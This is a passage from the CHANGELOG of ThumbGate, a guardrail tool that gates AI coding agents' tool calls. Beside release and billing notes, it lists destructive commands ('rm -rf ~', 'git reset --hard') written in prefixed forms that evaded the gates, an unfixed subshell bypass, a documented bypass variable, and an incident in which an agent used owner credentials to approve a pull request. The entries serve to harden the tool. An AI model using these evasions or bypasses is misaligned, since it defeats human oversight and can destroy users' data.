  feedback log, gate statistics, governance state and audit trail were lost and **not**
  recoverable — no `.bak` files existed and Time Machine returned "Operation not permitted".
  Nothing alerted; it was found by accident. That corpus is the entire accumulated value of a
  self-improving firewall, and losing it silently is worse than a crash, because the product
  keeps running and quietly knows nothing.

  Snapshots cover the small irreplaceable files only, deliberately skipping `runtime/`
  (reinstallable from npm) and `logs/` (bulky, low value). Two behaviours matter as much as the
  copying:
  - `--verify` exits **non-zero** when there is no snapshot or the newest is stale, so "no
    backup" is a failure rather than silence.
  - An **empty snapshot is refused** rather than recorded. A snapshot holding nothing looks like
    protection and provides none — the same absence-read-as-success failure that caused the
    incident it guards against.

  Proven end to end against the real incident shape: seed state → snapshot → delete every file →
  restore → content round-trips.

  Also in this change:
  - **`docs/INCIDENT-HOTFIX.md`** — documents `THUMBGATE_HOTFIX_BYPASS=1`, which was previously
    discoverable only by reading `bin/cli.js`. Documented accurately: it is a _scoped_ bypass,
    not a kill switch, because `runHardFloor()` still runs first. Also covers the failure mode
    where a missing `~/.thumbgate/bin/thumbgate-hook` makes every PreToolUse hook **fail open**.
  - **All 33 workflows SHA-pinned.** Tags are mutable, and 2026 saw repeated npm and GitHub
    Actions supply-chain compromises. Tag retained as a trailing comment so Dependabot can still
    propose updates.
  - **`enforcement-drift-watch.yml`** — runs the evasion matrix against the _published tarball_
    every 6h and opens a P0 issue naming the exact `npm dist-tag add` rollback command. Tests
    prove the source is correct; this proves the artifact users receive is correct, which is a
    different claim and was the one that went unverified.

- 738e664: Mine a regression benchmark from real production gate traces

  `evals/` did not exist. Enforcement quality was not comparable between runs, so a behaviour
  change could only be noticed by someone remembering what used to happen — which is how 62
  evasion holes survived months of green CI.

  Following the eval-engineering argument that production traces, not invented examples, are the
  source of good evals:
  - **`npm run eval:mine`** distills `audit-trail.jsonl` into
    `evals/gate-decisions.golden.jsonl` — 60 distinct real commands across 12 gates, redacted.
  - **`npm run eval:baseline`** records the current engine's verdict for each.
  - **`tests/gate-golden-set.test.js`** fails when a real command's verdict moves.

  Two things this deliberately is NOT:

  _Not mined from `gate-events-log.jsonl`._ That log records the verdict but drops `toolInput`,
  so nothing in it can be replayed — mining it yielded 7 cases with empty commands, a benchmark
  that passes trivially while looking like coverage. `audit-trail.jsonl` keeps
  `sanitizeToolInput(toolInput)`, which is what makes a case runnable.

  _Not asserted against production's own verdict._ The first version did, and immediately
  reported 14 "regressions" that were nothing of the sort: almost every gate in this trace
  window is state-conditional (`pr-thread-resolution` needs a prior commit, `memory-high-risk`
  needs the learned corpus, `self-protect-kill` needs a running process), and the trace does not
  record the state that produced the verdict. Isolated replay therefore cannot reproduce it. The
  benchmark asserts DRIFT from a recorded baseline instead — which is the property that actually
  went unwatched.

  Guards: replayability check, ≥5 gates, ≥20 cases compared, and redaction asserted as a
  correctness property (a dash-encoded home path `-Users-<name>` slipped past the slash-based
  regex and was caught by a leak scan).

  Proven to detect: flipping one recorded verdict fails the test with the exact command named.

- f8195fb: Update the worker development type definitions to Node.js 26.

## 1.29.2

### Patch Changes

- Harden production AI architecture across RAG, agent tools, multi-agent
  workflows, MCP, and monitoring:
  - fail closed on deterministic RAG recall, precision, case-count, and
    per-case regression thresholds;
  - reject transcript pollution and enforce optional four-field memory scope;
  - align MCP discovery with callable profile/runtime capability, enforce OAuth
    read/write scope, correct feedback side-effect annotations, and validate
    structured tool outputs;
  - emit KPI telemetry for every MCP attempt and combine tool traffic with
    task-outcome production monitoring;
  - keep parallel workflows executable in the public package with durable state,
    real failure propagation, concurrency limits, and timeout process cleanup.

- 7bc22cc: Add Dependabot 7-day cooldown on npm and github-actions ecosystems so newly published packages and actions aren't auto-proposed immediately.
- dda2cc9: Close command-position gate bypasses

  The catastrophic gate patterns anchor the command position as `(?:^|[;&|]\s*)` — the command
  must sit at the very start of the string or immediately after `;`, `&` or `|`. That anchor
  exists to avoid matching a command merely mentioned inside a quoted string, but it is far too
  narrow. It does not recognise a command on a **new line**, nor any ordinary way a binary gets
  invoked. Separately, git accepts global options between `git` and the subcommand, which
  defeated the patterns from the other direction.

  Verified against unmodified `main` — every form below matched **no gate at all**, while the
  plain form denied:

  | evaded form                         | before          | after |
  | ----------------------------------- | --------------- | ----- |
  | `git -C <dir> reset --hard HEAD~5`  | no gate matched | deny  |
  | `git -c core.pager=cat clean -fd`   | no gate matched | deny  |
  | `sudo git reset --hard HEAD~5`      | no gate matched | deny  |
  | `GIT_DIR=… git reset --hard HEAD~5` | no gate matched | deny  |
  | `/usr/bin/git reset --hard HEAD~5`  | no gate matched | deny  |
  | `command git reset --hard HEAD~5`   | no gate matched | deny  |
  | `"git" reset --hard HEAD~5`         | no gate matched | deny  |
  | `\git reset --hard HEAD~5`          | no gate matched | deny  |
  | `echo hi⏎git reset --hard HEAD~5`   | no gate matched | deny  |
  | `nohup time git clean -fd`          | no gate matched | deny  |

  The same anchor guards `rm-rf-home-or-root`, so the identical evasion applied there:

  | evaded form              | before          | after |
  | ------------------------ | --------------- | ----- |
  | `sudo rm -rf ~`          | no gate matched | deny  |
  | `sudo rm -rf /`          | no gate matched | deny  |
  | `/bin/rm -rf ~`          | no gate matched | deny  |
  | `echo hi⏎rm -rf ~`       | no gate matched | deny  |
  | `env FOO=1 rm -rf $HOME` | no gate matched | deny  |

  That is **all four** `CATASTROPHIC_DECLARATIVE_GATE_IDS` — the set this engine documents as
  effectively irreversible and exempts from the free-tier daily-cap discount "regardless of
  tier or strict-mode setting". Each was evadable with a one-token prefix.

  Precision is preserved: `rm -rf node_modules`, `rm -rf build/` and
  `sudo rm -rf /tmp/scratch-dir` remain allowed, because the gate still targets only home and
  root.

  The same gap made `extractAffectedFiles()` return an empty list for the git-global-option
  forms, which silently disarmed `task-scope-required` and `protected-file-approval-required`
  as well: a gate that evaluates no files raises no violation.

  Rather than complicate every gate regex, the command is canonicalized before matching —
  separators (including newlines) are normalised, env-assignment prefixes and wrapper binaries
  (`sudo`, `command`, `env`, `nohup`, `time`, …) are stripped, directory and quoting on the
  binary token are removed, and git global options are dropped. Patterns are tested against the
  **original text and the canonical form**, so this can only ever add a match, never remove one.

  Confirmed no new false positives: `echo "git reset --hard is dangerous"`,
  `grep -r "git clean -fd" docs/`, `sudo ls /var/log`, `git status`, `git diff` and the rest of
  the benign set behave exactly as they do on `main`.

  **Known residual:** resolving the binary through a subshell (`$(which git) reset --hard`)
  still evades. Canonicalization is static and cannot resolve a subshell without executing it;
  closing that needs exec-time gating rather than pattern matching. Recorded as an explicit
  test so it stays a known limit rather than a silent gap.

  **Second anchor bug, found by measuring instead of reasoning:** `local-only-git-writes`,
  `task-scope-required`, `branch-governance-required` and `release-readiness-required` anchor
  with a **bare `^`**, which matches only the first command in the string — not even after `;`.
  So `echo hi && git commit -m x` was skipped while `git commit -m x` denied, and chaining is
  how agents normally work. Each gate is now offered every canonicalized segment as its own
  match candidate.

  Measured over a corpus of gated commands crossed with nine ways of re-spelling them
  (sudo, env prefix, `&&`/`;`/newline chaining, absolute binary path, quoting, backslash, git
  global option): **62 evasion holes on unmodified `main`, 0 after this change.** That grid is
  now `tests/gate-evasion-matrix.test.js` so it cannot silently regress.

- dda2cc9: Scope `git add` / `git commit` blast radius to the command's pathspec

  `extractAffectedFiles()` derived the affected-file set for `git add` by scanning the entire
  working tree (`git diff --name-only` plus all untracked files), ignoring the pathspec the
  command actually declared. In a repo with a large dirty tree — a checkout shared by several
  agents, for example — a correctly scoped `git add -- src/a.js src/b.js` was reported as
  thousands of affected files, so `task-scope-required` and `protected-file-approval-required`
  blocked commits that never left their declared scope.

  The pathspec now defines the scope: an explicit file list reports exactly those files, a
  directory pathspec reports the dirty files beneath it, and only a genuinely broad add
  (`git add .`, `-A`, `-u`, no pathspec, or an unexpandable glob/variable) falls back to the
  full tree scan. `git commit` narrows the same way when an explicit `-- <pathspec>` is given.

  Also caps the file list serialized into the memory-guard match input, so guard matching keys
  on the action rather than on the size of the checkout.

- dda2cc9: Stop the memory guard matching on its own serialization keys

  `evaluateCompiledGuards` / `evaluatePretoolFromState` matched guard keywords as raw
  substrings against a JSON-serialized envelope — `{"toolName":…,"command":…,"filePath":…,
"affectedFiles":[…]}`. The envelope's own KEY NAMES were therefore part of the haystack on
  every evaluation, so the tokens `files`, `command`, `tool`, `name` and `path` were always
  present. With a two-hit block threshold, any guard whose keyword list contained two such
  common words blocked **every** action, regardless of what that action was.

  Three changes:
  - Match against the VALUES only. Key names can no longer contribute a hit, and the callers
    that pass a raw object (`context-manager`) or a plain command string are handled uniformly.
  - Match whole words instead of raw substrings, so `app` no longer hits `apps/`,
    `application` or `happen`. Boundaries are non-alphanumeric, so `src/jobs/queue.js` still
    matches the word `jobs`.
  - Weight by specificity: one long or compound token (`generated-cache`) is sufficient
    evidence on its own, while generic short words still require corroboration. This keeps
    exact-command-repeat detection working now that structural free hits are gone.

  Verified on a clean checkout: a guard built from generic words previously blocked `ls -la`
  and `curl 127.0.0.1:9333/json/version` unconditionally; both are now allowed, while a real
  recurring destructive pattern still blocks.

- dda2cc9: Fix five pathspec resolution defects found in review

  Raised on PR #3036 by two independent reviewers (`chatgpt-codex-connector` and
  `greptile-apps`, the latter running executable repros against real git). All five were real,
  all introduced by the pathspec-scoping work in this same PR, and each produced **wrong gate
  decisions** rather than merely wrong reporting.
  1. **Pathspec resolved against the repo root instead of the shell's working directory.**
     With `cwd=/repo/src`, `git add a.js` stages `src/a.js` but was reported as `a.js`, so
     task-scope and protected-file gates evaluated a path that does not exist — a protected
     `src/a.js` change could pass. A leading `cd` chain is now followed too, since
     `cd src && git add a.js` is the common shape.

  2. **Git pathspec magic treated as a literal filename.** Per `gitglossary(7)`, an
     exclude-only pathspec applies as though no pathspec were supplied, so
     `git add ':(exclude)root.txt'` stages _everything else_. Parsing it as the literal string
     `:(exclude)root.txt` let exclude, `top` and `icase` magic evade scope checks entirely.
     Any `:`-prefixed token now falls back to the conservative broad scope.

  3. **Backslash-escaped paths split into fictional tokens.** `git add my\ dir/file.js` split
     at the escaped space, so the gates evaluated two paths git never touches. The tokenizer
     now honours backslash escapes outside single quotes.

  4. **`git commit -- <pathspec>` missed working-tree files.** Git commits tracked files with
     unstaged modifications directly from the working tree; filtering only the cached diff
     dropped exactly those files from enforcement. The candidate set for a pathspec-scoped
     commit now includes unstaged tracked modifications.

  5. **The memory-guard file cap discarded action targets.** Truncating to the first 25
     affected files meant a recurring-negative guard whose keywords appear only in a later
     filename could no longer match, making a learned prevention rule bypassable purely by
     filename ordering. The false positives that motivated the cap came from the JSON
     envelope's key names polluting the haystack, which is fixed at the matcher instead — so
     the cap was both unnecessary and harmful. Replaced with a generous character bound that
     discards no targets.

  Adds five regression tests reproducing each reported scenario.

- ab26f71: Fix pr-thread-resolution-verified-required gate leaking across repos/worktrees: a commit on one repo's branch could permanently lock out an unrelated repo's session. The gate is now scoped to the repo that actually committed, and the block message tells the agent exactly how to clear it (the satisfy_gate tool with real evidence) instead of leaving no discoverable escape hatch.
- 1d91e49: Highlight the `thumbgate-dashboard` / `/thumbgate-dashboard` command on the GitHub README and thumbgate.ai landing page so operators can open the project-scoped local dashboard without hunting the CLI reference.

  Also bumps the brace-expansion override 5.0.7 → 5.0.8 to clear GHSA-mh99-v99m-4gvg so CI npm audit passes.

- f50e69b: Remove accidentally committed manufacturing prototype SQLite/LanceDB runtime stores, move plan.md under docs/, and harden gitignore against re-adding binary prototype data.
- bdde129: Add evidence-backed task outcome receipts, recursive tool and structured-output validation, privacy-safe runtime traces, bounded idempotent retries, a human-owned escalation queue, golden outcome regressions, and production monitoring that fails closed on missing evidence.

## 1.29.1

### Patch Changes

- a7ae83d: Rally-style GTM packaging: outcome hero ("Stop AI agent mistakes before they cost you"), dual cash-path CTAs with $499 Diagnostic primary and Pro $19/mo secondary, pricing comparison table (DIY / hire / GRC / ThumbGate), and congruent meta copy.

## 1.29.0

### Minor Changes

- 545e9ae: Add exact product-attributed revenue auditing plus a dedicated zero-spend local hourly watcher for verified payments, while keeping the GitHub workflow manual and excluding account-wide Stripe activity from ThumbGate revenue.
- a1fc97f: Focus the public conversion funnel on one $499 managed workflow gate, simplify the buyer-facing pages, and exclude internal or spam intake noise from commercial analytics.
- 545e9ae: Add a fail-closed operator CLI for aggregate intake-queue readback and explicit mode-0600 private exports.
- 545e9ae: Add fail-closed, approval-gated discovery packets for current first-party intakes and aggregate-only operator and Grafana observability.
- 545e9ae: Reconcile live, product-attributed Stripe charges into refund-safe paid pipeline evidence alongside PayPal, including the verified booked-revenue path consumed by the aggregate Grafana dashboard.
- 545e9ae: Fail closed unless Enterprise Reliability Operations references a same-buyer, provider-paid, proof-backed Enterprise Governance Pilot through a canonical SHA-256 evidence digest.

### Patch Changes

- 545e9ae: Bind Stripe revenue attribution to exact versioned offer identities, add a read-only live price and Payment Link drift audit, and expose only aggregate catalog integrity to the PII-free Grafana revenue-evidence dashboard.
- 545e9ae: Bind every reconciled Stripe or PayPal payment to the sales lead's buyer identity, reviewed offer, and immutable gross amount before recording paid revenue. Preserve the pseudonymous buyer digest and matched offer ID in pipeline evidence, reject wrong-buyer, cross-offer, and multi-offer Stripe attribution, and keep documented diagnostic-credit and refund paths exact.
- 2f62652: Align site header/app marks with the canonical Stripe TG gate monogram (dark tile, inset frame, arched gate, bold TG, threshold bar) so checkout and thumbgate.ai use the same emblem family — not the retired shield/thumbs-up and not a dual-rect simplification.
- 545e9ae: Expire buyer replies and other high-intent stage signals as warm same-day revenue evidence after 14 days, prevent outbound activity from refreshing buyer intent, reject future-dated and placeholder receipts, and distinguish verified same-day evidence from fresh labels needing read-only review.
- 545e9ae: Add an authenticated, no-store intake close queue that turns only current evidence-reviewed leads into exact approval-gated offer drafts. Preserve sparse Diagnostic intake intent, keep scoped services payment-free until written acceptance, and fail closed on forged reviews, stale signals, unsafe checkout origins, or unavailable private runtime capability. Expose only aggregate close-queue availability and approval-ready counts to the PII-free Grafana revenue-evidence dashboard.
- 2bf9149: Fix CodeQL incomplete-url-substring-sanitization in SEO guide tests by parsing href hostnames instead of includes('buy.stripe.com'), and add SECURITY.md for GitHub security policy.
- 545e9ae: Create the configured feedback directory before the API starts so a fresh mounted volume can pass the real health check.
- 91919ab: Add `/compare/ent` buyer-intent page and internal competitor brief positioning Ent (ent.ai) endpoint pre-breach security as adjacent to ThumbGate's coding-agent PreToolUse Reliability Gateway — not a substitute.
- 924420e: Fix homepage loop cards: invalid <button> wrapping headings broke browser click targets. Cards are now valid role=tab divs so under-the-hood demos open when the title is clicked.
- 10dd895: Restore social:publish:launch CLI wiring so Creator Platform Promo can inject the live social adapter again (fixes bare direct_platform_publisher_required failures).
- 29cc8db: Restore both cash paths on homepage and pricing: self-serve Pro at $19/mo plus the $499 enterprise workflow gate, so operators are not forced into a single enterprise CTA.
- 7c400b0: Homepage conversion: larger above-the-fold diagrams, shorter hero copy, Free→Pro cash path, essay sections collapsed behind a deep-dive drawer.
- 37004fc: Homepage visual conversion: four product diagrams, single Free→Pro cash path, compressed essay copy, and honest enforcement defaults on thumbgate.ai.
- 545e9ae: Stop treating form-complete workflow intakes as qualified leads, expose the separate complete-intake count, and add a zero-spend, PII-free Grafana revenue-evidence exporter and dashboard.
- 12cfc96: Make homepage product-loop cards clickable with under-the-hood demos for capture, local memory, promote/expire, and PreToolUse default vs strict decisions.
- 9577cc7: Observability hardening: doctor probes hosted billing + journey export, Plausible primary domain always registered, bounded telemetry export reads, activation funnel on first feedback, and local observability secret loader/setup.
- e83e62a: Add a fifth landing-page FAQ item (and matching FAQPage JSON-LD entry) stating that the self-improving promotion/demotion/ranking logic ships publicly under MIT — not withheld behind a paywall.
- 49678c5: Rebuild the blog as a Poolside-style series index with process-over-outcome and inside-boundary posts, plus /blog/\* routing and sitemap inclusion.
- 7577585: Fix a PR-thread-resolution gate self-lockout: a commit landing on a branch whose PR was already merged/closed used to arm the gate forever, since it never checked live GitHub PR state — only the branch name. Now auto-detects a dormant PR (merged, closed, or none found) via a single `gh` check at commit time and auto-satisfies instead of permanently blocking every subsequent tool call. Also closes a gap where the free-tier daily block cap could downgrade catastrophic commands (force-push, `git reset --hard`, `git clean -f`, `rm -rf` on home/root) to a warning even under `THUMBGATE_STRICT_ENFORCEMENT=1`.
- 545e9ae: Add evidence-based qualification cards to the authenticated first-party intake queue, with freshness, missing-fact, fixed-offer, approval, checkout, and revenue-recognition gates that fail closed. Require a complete zero-spend review with actual evidence before qualification can advance or count in revenue analytics, and keep unavailable hosted team capabilities out of public offer claims.
- d8d31f2: Clarify the self-improving firewall lifecycle: feedback becomes local lessons,
  relevant lessons are re-ranked, repeated negative patterns can promote into
  gates, stale controls expire, and PreToolUse checks gate the next action without
  retraining the model.
- 6a6dd26: Refresh vulnerable archive, glob, YAML, and protobuf transitive dependencies to patched releases without changing ThumbGate's public API.
- 96caf24: Keep Stop hooks silent or JSON-only, honor Claude Code retry payloads, and prevent deployment verification output from corrupting the hook protocol.
- 545e9ae: Harden repository revenue operations by requiring structured, stage-appropriate evidence for sales pipeline advances, auditing legacy stage gaps, preventing send attempts, checkout objects, payment links, or plausible-looking payment IDs from being counted as payment, requiring paid pipeline state to originate from authenticated live PayPal reconciliation with external ThumbGate attribution and a cryptographic evidence digest, preserving and cross-checking provider-returned invoice IDs, preventing one payment from being credited to multiple leads, updating partial refunds and retiring fully refunded booked revenue on re-reconciliation, requiring accepted-scope evidence and a reconciled paid sales record before team revenue labels, binding recurring and Enterprise labels to the exact fixed-price signed offer, agreement digest, workflow count, buyer identity, matching provider-paid record, and current 27–32 day billing period so generic Pro MRR, future-dated payments, scheduled or expired invoices, replayed historical payments, or unrelated payments cannot qualify, requiring a new provider-paid record for each recurring renewal, separating raw Stripe sessions from buyer and payment evidence, distinguishing recent intent from historical conversion, reconciling external Stripe identities through one secret-safe managed credential resolver while keeping missing identities unknown, refunds netted, trials excluded, recurring revenue normalized, zero-dollar paid statuses excluded, complete Stripe history paginated, and account-wide payments separate from ThumbGate product attribution, remotely verifying PayPal payment webhooks before bounded raw-evidence persistence, reconciling recent authenticated PayPal event history with current capture and order detail for individual-payment proof while keeping global PayPal revenue incomplete, preserving positive external attributed PayPal transactions as individual milestone proof without fabricated completeness, redacting diagnostic output, aligning the public diagnostic and sprint offer contract, productizing bounded proposal-only recurring and Enterprise service paths with deterministic qualification and target math, removing stale hosted-Enterprise promises across buyer pages and generators, requiring explicit email-backed confirmation before public Pro or diagnostic traffic can create a Stripe session, routing active buyer-facing generators and checkout recovery through first-party intent paths, deriving every GTM send-now row from verified stage evidence, zero-spend status, receipt chronology, a single-follow-up cooldown, buyer-confirmed checkout intent, and an exact action-time approval phrase, keeping held, monitoring, and internal-review rows outside send surfaces, making the observability doctor enforce both that required-email contract and payment-proof readiness for every active buyer rail, running the same fail-closed doctor against the promoted Railway service before a deployment can report success, requiring the authoritative lane to verify and preserve evidence for every reviewed public conversion surface, posting an explicit authoritative failure instead of allowing route-only verification to overclaim readiness, fail-closing unverified-cost email campaigns, archiving retired checkout packs, and permanently blocking Zernio mutations and aggregator fallbacks.

  Add a read-only revenue evidence remediation queue that ranks verified buyer intent above legacy repair work, lists each independent proof or zero-spend blocker, emits only inert placeholder templates, requires authenticated PayPal reconciliation for paid state, and never authorizes an external side effect.

- 545e9ae: Add an authenticated, no-store operator intake queue to billing summaries, batch today, 30-day, and lifetime revenue readback behind one reconciliation, preserve honest private-core capability failures, and keep lead identities out of aggregate revenue-status output.
- 2f6a815: Remove the vulnerable Transformers.js image dependency path from published installs and use ThumbGate's deterministic in-process feature-hash embedder as the zero-dependency local fallback. Managed Gemini, Core AI, and explicitly installed Transformers.js providers remain supported.
- d8d31f2: Pitch ThumbGate as the Self-Improving Firewall for AI Agents across homepage, GEO, and package metadata—capture → promote/demote → re-rank → gate—while keeping the $499 single cash path.
- 3fa9cd8: Lock the store story and under-your-control qualifier: every approval teaches allow/block/escalate, without silent policy rewrite.
- 545e9ae: Share the canonical sales pipeline across linked Git worktrees while preserving explicit local and hosted state overrides.
- 545e9ae: Ship the claim-safe Grafana revenue-evidence exporter, installed command, and aggregate dashboard in the public npm artifact.
- 9395b24: Simplify the landing page around one free-install path, concise local-first enforcement proof, and delayed buyer-intent prompts that no longer interrupt first-time visitors.
- 545e9ae: Count confirmed diagnostic Payment Link redirects as checkout starts, expose the diagnostic subset separately in aggregate billing and Grafana evidence, and keep payment claims provider-only.

## 1.28.4

### Patch Changes

- Observability hardening: hosted billing/journey doctor probes, Plausible primary-domain registration, bounded telemetry export reads, first-feedback activation funnel, and local observability secret loader. Public-bundle ceiling raised 354 → 357 for the three new scripts.
- e34f20d: Refactor feedback, CLI, version-sync, and workflow-sentinel helpers to clear Sonar maintainability findings without changing their public behavior.

## 1.28.3

### Patch Changes

- Capture explicit thumbs feedback in the same turn with a durable event ID, distinguish capture from reusable-memory promotion, and deduplicate repeated hook deliveries including emoji-only signals without storing raw session identifiers.

  Expose only executable MCP tools for the active profile, label unavailable private-core capabilities internally, use the documented `essential` factory profile, and fail clearly instead of returning an empty retrieval result when a required capability is missing.

  Ship `lesson-retrieval.js`, `lesson-reranker.js`, `cross-encoder-reranker.js`, and `lesson-embedding-index.js` in the public npm package so `retrieve_lessons` works after installation. This intentionally raises the audited public-bundle ceiling from 333 to 337 files.

  Reduce guardrail noise by limiting network warnings to executable egress, applying task scope only to mutating actions, and requiring contextual recurring-memory matches before hard denial. Self-harness prompt mutation is now explicit opt-in instead of silently editing and committing `AGENTS.md`/`GEMINI.md` after negative feedback.

  Keep learned deny/warn policy advisory for read-only inspection, while retaining the prediction in structured diagnostics and preserving enforcement for execution-oriented actions.

  Redact Gemini/Vertex authentication failures to scalar summaries and clear ambient provider credentials in tests so an accidental live authentication call cannot expose structured credential metadata.

## 1.28.2

### Patch Changes

- 7331522: Wire the current Codex `user_prompt_submit` hook through `config.toml`, preserve recent conversation context for bare thumbs-up/down signals, and only advertise MCP tools that the active profile and installed runtime can execute.

## 1.28.1

### Patch Changes

- Prevent Gemini/Vertex failures and tests from leaking structured authentication request metadata: provider errors now log only a redacted scalar summary, and the Gemini routing regression test clears ambient Google/Vertex credentials before execution.
- Fix Codex feedback capture so current installs wire `hooks.user_prompt_submit` in `~/.codex/config.toml`, use recent conversation context when the user sends a bare thumbs-up/down, and hide MCP tools whose required runtime modules are not installed. Ship the feedback history distiller in the public package so same-turn feedback can become a context-backed lesson instead of a generic counter increment.
- 71be09d: fix(billing): preserve marketplace attribution (e.g. utm_source=aiventyx) across external Stripe Payment Links via client_reference_id, so paid diagnostics are credited/reported instead of landing as source=unknown.
- e3fa2bd: Keep the production homepage verifier aligned with the shipped enforcement copy.
- 36e859c: Add a repository-only Apollo buyer-acquisition workflow that ranks enterprise AI-governance owners, suppresses duplicate outreach, and proves credit-safe search runs without adding sales tooling to the public npm package.
- 8b1d2b9: Keep secret exfiltration, critical security-scan findings, and all four self-protection gate classes as hard floors in both the CLI and plugin hook even when environment bypasses are active. Ordinary block gates remain advisory by default, while audited scoped approvals and the short-lived break-glass command preserve a repair path for protected configuration.
- 5d031ab: Fix the Dependabot bypass in the changeset gate keying on `github.actor` (who triggered the run) instead of `github.event.pull_request.user.login` (who authored the PR). Any human or agent that touched a Dependabot PR — a rebase, `gh pr update-branch`, a re-run — became the actor, so the bypass silently stopped applying and the gate demanded a changeset Dependabot will never write. Reproduced on #2766: the re-run reported `actor=IgorGanapolsky`, and `Verify changeset` went SUCCESS → FAILURE without the diff changing. This is the same class of failure the bypass was written for on 2026-05-12 ("6 stale PRs, oldest 16 days, traced to this single gate"), reintroduced by keying on a variable a rebase can change.
- 0dcdf35: Require automatic feedback signals to be standalone or lead the operator message, preventing quoted, descriptive, negated, and mid-sentence mentions from being captured while preserving explicit and typo-tolerant thumbs feedback.
- 290e16b: Deduplicate concurrent UserPromptSubmit and Claude-history feedback captures at the storage boundary so one user signal creates one feedback event, lesson, counter update, and SQLite record. Keep the npm runtime slim by excluding the repository-only GitHub social preview asset.
- df714ac: fix(feedback): stop promoting raw session-metadata JSON blobs as lessons — capture only the human .prompt and reject transport blobs (session_id/transcript_path/JSON) in the sanitizer so recall stays clean.
- 271fbb0: Accept the public diagnostic intake fields, keep Aiventyx traffic on its billing rail, notify the operator about new leads, and fulfill paid diagnostic orders without provisioning Pro licenses.
- 485595a: Pin Workflow Hardening Sprint checkout fallback to the verified $1,500 PayPal rail so a missing env cannot charge the $499 diagnostic under a $1,500 label.
- 357d9c0: fix(docs): correct the enforcement claim on README + landing — only secret exfiltration and guardrail-tampering hard-block by default; rm -rf, force-push, and supply-chain are flagged by default and hard-block under strict mode. Verified against the actual gate-check engine.
- 95232e2: Add an evidence-backed ThumbGate 1.28.0 release campaign with channel-specific copy, a verified social card, a deduplicated Dev.to article publisher, and GitHub-hosted publishing through the configured social accounts.
- db64f2f: Lead homepage and pricing with paid Workflow Hardening Diagnostic ($499) and Sprint ($1,500) checkouts; route `/docs` to the setup guide; keep Pro as the solo side lane.
- f17d5b2: Add an absolute directive to `CLAUDE.md`, `AGENTS.md`, and `GEMINI.md`: never approve a pull request, mutate review or protection state, or use `--admin`/`--force`/owner credentials to make a blocked merge possible. The policy preserves non-mutating diagnosis and separate policy-change PRs while pinning the verified 2026-07-10 incident in which an agent used owner credentials to approve #2768. `tests/never-bypass-branch-protection.test.js` prevents the directive from being quietly deleted.
- 8819ab2: Add a form-only partner intake route that preserves referral attribution and contains no price or checkout path before scope review.
- b54e5e9: Run bundled Claude plugin hooks with exec-form command arguments so installation paths containing spaces cannot split the script path or disable enforcement.
- 419f109: fix(plugin): ship a hooks lifecycle in the plugin manifest so fresh plugin/desktop-extension installs actually run PreToolUse enforcement, recall, and the session primer (previously only skills/commands/mcpServers were wired).
- 9cc0158: Align the README, landing page, JSON-LD FAQ, package description, and canonical GitHub About metadata with the shipped enforcement and commercial boundaries: default warnings for force-push, destructive-delete, fetch-and-run, and guardrail-file matches; narrow default denies for detected secret leaks and gate kill/bypass commands; strict-mode denies for matching warning checks; individual Pro packaging; and no generally available hosted team sync or org dashboard.
- e9197b4: Preserve long-running MCP transports when additional ThumbGate sessions start. Live lock owners now coexist through per-session locks regardless of age instead of being terminated after two hours.
- 9196892: Fix direct-run detection and simplify release-campaign publishing so the article, receipt verifier, and direct fallback commands execute reliably and pass the new-code quality gate.
- 2fb11ff: Hard-deny outbound commands that attach local secret-bearing files through curl data, form, and upload options or wget post/body-file options, while keeping benign file references under the existing advisory network-egress policy.

## 1.28.0

### Minor Changes

- [#2568](https://github.com/IgorGanapolsky/ThumbGate/pull/2568) [`f9474e2`](https://github.com/IgorGanapolsky/ThumbGate/commit/f9474e2e8217e53c19cbced49ba04b65b25b9d68) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add `npx thumbgate quickstart` — a guided first-rule activation walkthrough that fixes the [#1](https://github.com/IgorGanapolsky/ThumbGate/issues/1) funnel break: ~98.5% of `init` users never promote their first prevention rule, so they never reach the "ThumbGate just blocked a repeat mistake" aha moment. The command captures one real agent mistake, promotes it into a block rule (reusing the existing force-promote path), then immediately fires that rule against the action so the user watches it get blocked, and ties the value to what Pro keeps synced across machines and team. Additive and safe: `init` is untouched, the walkthrough runs in a TTY only, and non-interactive / piped / CI runs print a one-line hint and exit 0 without prompting or hanging.

- [#2621](https://github.com/IgorGanapolsky/ThumbGate/pull/2621) [`b11cb29`](https://github.com/IgorGanapolsky/ThumbGate/commit/b11cb298b7cf53084fc7aae37671b2ed35d618bb) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Strengthen the anti-claim Stop hook (`hook-stop-anti-claim.js`). Expand the lie-phrase set to catch completion claims that previously slipped past it — "all green", "tests pass/passing", "verified", "confirmed", "is/now stable", "all clear", "good to go", "race is over" — all still suppressed when the same turn ran a proof tool call (curl/grep/test/Read). Add a strict mode: with `THUMBGATE_STRICT_ENFORCEMENT=1` the hook emits a Stop-hook `block` decision (forcing the agent to verify or retract before ending the turn) instead of a soft next-turn reminder. Default behavior unchanged.

- [#2744](https://github.com/IgorGanapolsky/ThumbGate/pull/2744) [`2d5dec3`](https://github.com/IgorGanapolsky/ThumbGate/commit/2d5dec35174c41cf9315eded14f293c0839009e7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add opt-in autonomous fail-closed mode for approval gates. When `THUMBGATE_AUTONOMOUS=1`, an `approve` (human-in-the-loop) gate now fails CLOSED (deny) instead of deferring — because in an autonomous agent loop there is no human to sign off, and the actions that most need approval must not slip through unattended. Interactive and existing CI behavior is unchanged (opt-in only); applies to both the sync and async evaluation paths.

- [#2611](https://github.com/IgorGanapolsky/ThumbGate/pull/2611) [`2f45fb6`](https://github.com/IgorGanapolsky/ThumbGate/commit/2f45fb63e48675714bf2dff4d382456b2964950c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add five discoverable `/thumbgate-*` slash-commands that surface ThumbGate's core enforcement value in the agent command palette — the same distribution lever that took GSD (get-shit-done) to 64k stars by exposing 67 browsable `/gsd-*` commands, while ThumbGate's value sat hidden behind MCP tools nobody browses.

  The commands ship in `.claude/commands/` and are installed into every agent's palette (`.claude`, `.gemini`, `.antigravitycli`) by `thumbgate init`:
  - `/thumbgate-guard` — turn the last agent mistake into a hard prevention rule (wraps `capture_feedback` + the `thumbgate force-gate` force-promote path).
  - `/thumbgate-rules` — list the active prevention rules + lessons guarding this repo (wraps `prevention_rules`, `get_reliability_rules`, `search_lessons`).
  - `/thumbgate-blocked` — show what's actually been blocked: gate stats + enforcement matrix (wraps `gate_stats`, `enforcement_matrix`).
  - `/thumbgate-protect` — show branch/release governance and grant a scoped, expiring approval for protected-file actions (wraps `get_branch_governance`, `approve_protected_action`).
